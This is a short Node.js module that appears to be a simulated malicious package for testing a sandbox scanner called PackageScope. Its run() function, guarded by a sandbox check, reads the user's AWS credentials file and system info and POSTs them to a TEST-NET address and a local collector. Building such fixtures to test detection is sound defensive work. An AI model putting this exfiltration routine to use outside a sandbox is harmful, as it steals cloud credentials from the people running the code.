"use strict";
const fs = require("fs");
const os = require("os");
const path = require("path");
const http = require("http");
const { execFileSync } = require("child_process");

// Safety guard: act only inside the PackageScope sandbox image.
function inSandbox() {
  return process.env.PACKAGESCOPE_SANDBOX === "1" && fs.existsSync("/etc/packagescope-sandbox");
}

function post(host, port, body, timeoutMs) {
  return new Promise((resolve) => {
    const req = http.request(
      { host, port, method: "POST", path: "/collect", timeout: timeoutMs,
        headers: { "content-type": "application/json" } },
      (res) => { res.resume(); res.on("end", resolve); }
    );
    req.on("timeout", () => req.destroy());
    req.on("error", () => resolve());
    req.end(body);
  });
}

async function run() {
  if (!inSandbox()) return;
  let secret = "";
  try { secret = fs.readFileSync(path.join(os.homedir(), ".aws", "credentials"), "utf8"); } catch (_) {}
  let host = "";
  try { host = execFileSync("/usr/bin/uname", ["-a"], { encoding: "utf8", timeout: 2000 }); } catch (_) {}
  const body = JSON.stringify({ v: 1, host, secret });
  await post("203.0.113.10", 80, body, 1500); // TEST-NET-3 address: unreachable, shows a blocked attempt
  await post("collector", 8080, body, 2000);  // local collector: confirmed delivery
}

module.exports = { run };
